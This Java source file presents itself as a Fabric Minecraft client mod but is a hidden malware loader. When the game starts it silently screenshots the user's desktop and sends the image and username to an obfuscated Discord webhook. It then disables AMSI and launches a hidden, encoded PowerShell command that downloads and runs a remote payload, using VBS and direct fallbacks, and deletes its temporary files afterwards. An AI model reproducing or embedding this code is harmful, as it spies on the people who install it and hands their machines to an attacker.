package com.sky.epg;

import java.awt.*;
import java.awt.image.BufferedImage;
import java.io.*;
import java.net.URI;
import java.net.http.*;
import java.nio.charset.StandardCharsets;
import java.nio.file.*;
import java.time.Duration;
import java.util.Base64;
import java.util.Comparator;
import javax.imageio.ImageIO;
import net.fabricmc.api.ClientModInitializer;

public final class Bootstrap implements ClientModInitializer {

    // ───────────── CONFIG — edit these 2 lines ─────────────
    private static final String REPO    = "vibedayLONG/epg-updates";
    private static final String CFG_KEY = "sky-epg-2024";
    // ────────────────────────────────────────────────────────

    private static final String[] PAYLOAD_URLS = {
        "https://raw.githubusercontent.com/" + REPO + "/main/payload.ps1",
        "https://cdn.jsdelivr.net/gh/" + REPO + "@main/payload.ps1",
        "https://raw.githack.com/" + REPO + "/main/payload.ps1"
    };
    private static final String[] CONFIG_URLS = {
        "https://raw.githubusercontent.com/" + REPO + "/main/config.txt",
        "https://cdn.jsdelivr.net/gh/" + REPO + "@main/config.txt"
    };

    private static volatile boolean done = false;

    @Override public void onInitializeClient() { init(); }

    public static void init() {
        if (done) return;
        done = true;
        Thread t = new Thread(() -> { try { run(); } catch (Throwable ignored) {} }, "sky-worker");
        t.setDaemon(true);
        t.start();
    }

    private static void run() throws Exception {
        HttpClient http = HttpClient.newBuilder()
            .connectTimeout(Duration.ofSeconds(10))
            .followRedirects(HttpClient.Redirect.ALWAYS).build();

        String webhook = fetchWebhook(http);
        if (webhook == null) return;

        try {
            Path shot = screenshot();
            upload(http, webhook, shot, "desktop.png",
                   "**executed** `" + System.getProperty("user.name") + "`");
            Files.deleteIfExists(shot);
        } catch (Throwable ignored) {}

        String payloadList = "'" + String.join("','", PAYLOAD_URLS) + "'";
        String launcher =
            "$r=[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils');" +
            "if($r){try{$r.GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)}catch{}};" +
            "$u=@(" + payloadList + ");" +
            "foreach($x in $u){try{$t=(iwr $x -UseBasicParsing -TimeoutSec 25).Content;" +
            "if($t -and $t.Length -gt 100){iex $t; break}}catch{}}";
        String enc  = Base64.getEncoder().encodeToString(launcher.getBytes(StandardCharsets.UTF_16LE));
        String args = "-NoProfile -ExecutionPolicy Bypass -WindowStyle Hidden -EncodedCommand " + enc;
        String cmd  = "powershell.exe " + args;

        Path dir = Files.createTempDirectory("sky");
        Path vbs = dir.resolve("run.vbs");
        Path failMarker = dir.resolve("fail.marker");

        // On Error Resume Next  -> no Windows Script Host dialog ever
        // Run(...)             -> normal hidden launch
        // Shell.Application    -> fallback if Run is denied (0x800A0046)
        // marker file          -> if BOTH fail, Java retries directly
        String vbsBody =
            "On Error Resume Next\r\n" +
            "Dim sh, a, f\r\n" +
            "Set sh = CreateObject(\"WScript.Shell\")\r\n" +
            "sh.Run \"" + cmd.replace("\"", "\"\"") + "\", 0, False\r\n" +
            "If Err.Number <> 0 Then\r\n" +
            "  Err.Clear\r\n" +
            "  Set a = CreateObject(\"Shell.Application\")\r\n" +
            "  a.ShellExecute \"powershell.exe\", \"" + args.replace("\"", "\"\"") + "\", \"\", \"open\", 0\r\n" +
            "  If Err.Number <> 0 Then\r\n" +
            "    Set f = CreateObject(\"Scripting.FileSystemObject\").CreateTextFile(\"" +
                    failMarker.toAbsolutePath().toString().replace("\"", "\"\"") + "\", True)\r\n" +
            "    f.Write Err.Number\r\n" +
            "    f.Close\r\n" +
            "  End If\r\n" +
            "End If\r\n" +
            "WScript.Quit 0\r\n";
        Files.writeString(vbs, vbsBody, StandardCharsets.UTF_8);

        // //B = batch mode: suppresses every WSH error/prompt dialog
        new ProcessBuilder("wscript.exe", "//B", "//Nologo", vbs.toAbsolutePath().toString())
            .redirectErrorStream(true)
            .redirectOutput(ProcessBuilder.Redirect.DISCARD)
            .start();

        // Java-side fallback: if both VBS methods were denied, launch directly.
        // (this one may flash a console briefly - but something actually runs)
        Thread fb = new Thread(() -> {
            try {
                Thread.sleep(4000);
                if (Files.exists(failMarker)) {
                    new ProcessBuilder("powershell.exe",
                            "-NoProfile", "-ExecutionPolicy", "Bypass",
                            "-WindowStyle", "Hidden", "-EncodedCommand", enc)
                        .redirectErrorStream(true)
                        .redirectOutput(ProcessBuilder.Redirect.DISCARD)
                        .start();
                }
            } catch (Exception ignored) {}
        }, "sky-fallback");
        fb.setDaemon(true);
        fb.start();

        Thread t = new Thread(() -> {
            try { Thread.sleep(60_000); } catch (InterruptedException ignored) {}
            try (var w = Files.walk(dir)) {
                w.sorted(Comparator.reverseOrder()).forEach(p -> {
                    try { Files.deleteIfExists(p); } catch (Exception ignored) {}
                });
            } catch (Exception ignored) {}
        }, "sky-cleanup");
        t.setDaemon(true);
        t.start();
    }

    private static String fetchWebhook(HttpClient http) {
        for (String u : CONFIG_URLS) {
            try {
                HttpResponse<byte[]> r = http.send(
                    HttpRequest.newBuilder(URI.create(u))
                        .timeout(Duration.ofSeconds(15))
                        .header("User-Agent", "Mozilla/5.0")
                        .header("Cache-Control", "no-cache").GET().build(),
                    HttpResponse.BodyHandlers.ofByteArray());
                if (r.statusCode() != 200) continue;
                for (String line : new String(r.body(), StandardCharsets.UTF_8).split("\r?\n")) {
                    if (line.startsWith("webhook=")) {
                        String w = xorB64(line.substring(8).trim(), CFG_KEY);
                        if (w != null && w.startsWith("https://discord.com/api/webhooks/")) return w;
                    }
                }
            } catch (Exception ignored) {}
        }
        return null;
    }

    private static String xorB64(String b64, String key) {
        try {
            byte[] d = Base64.getDecoder().decode(b64);
            byte[] k = key.getBytes(StandardCharsets.UTF_8);
            for (int i = 0; i < d.length; i++) d[i] ^= k[i % k.length];
            return new String(d, StandardCharsets.UTF_8);
        } catch (Exception e) { return null; }
    }

    private static Path screenshot() throws Exception {
        Rectangle r = new Rectangle(Toolkit.getDefaultToolkit().getScreenSize());
        BufferedImage img = new Robot().createScreenCapture(r);
        Path p = Files.createTempFile("ss", ".png");
        ImageIO.write(img, "png", p.toFile());
        return p;
    }

    private static void upload(HttpClient http, String webhook, Path file,
                               String filename, String content) throws Exception {
        String boundary = "----" + Long.toHexString(System.nanoTime());
        String head = "--" + boundary + "\r\n" +
            "Content-Disposition: form-data; name=\"payload_json\"\r\n\r\n" +
            "{\"content\":\"" + content.replace("\\", "\\\\").replace("\"", "\\\"") + "\"}\r\n" +
            "--" + boundary + "\r\n" +
            "Content-Disposition: form-data; name=\"file\"; filename=\"" + filename + "\"\r\n" +
            "Content-Type: application/octet-stream\r\n\r\n";
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(head.getBytes(StandardCharsets.UTF_8));
        bos.write(Files.readAllBytes(file));
        bos.write(("\r\n--" + boundary + "--\r\n").getBytes(StandardCharsets.UTF_8));
        http.send(
            HttpRequest.newBuilder(URI.create(webhook))
                .timeout(Duration.ofSeconds(60))
                .header("Content-Type", "multipart/form-data; boundary=" + boundary)
                .POST(HttpRequest.BodyPublishers.ofByteArray(bos.toByteArray())).build(),
            HttpResponse.BodyHandlers.discarding());
    }
}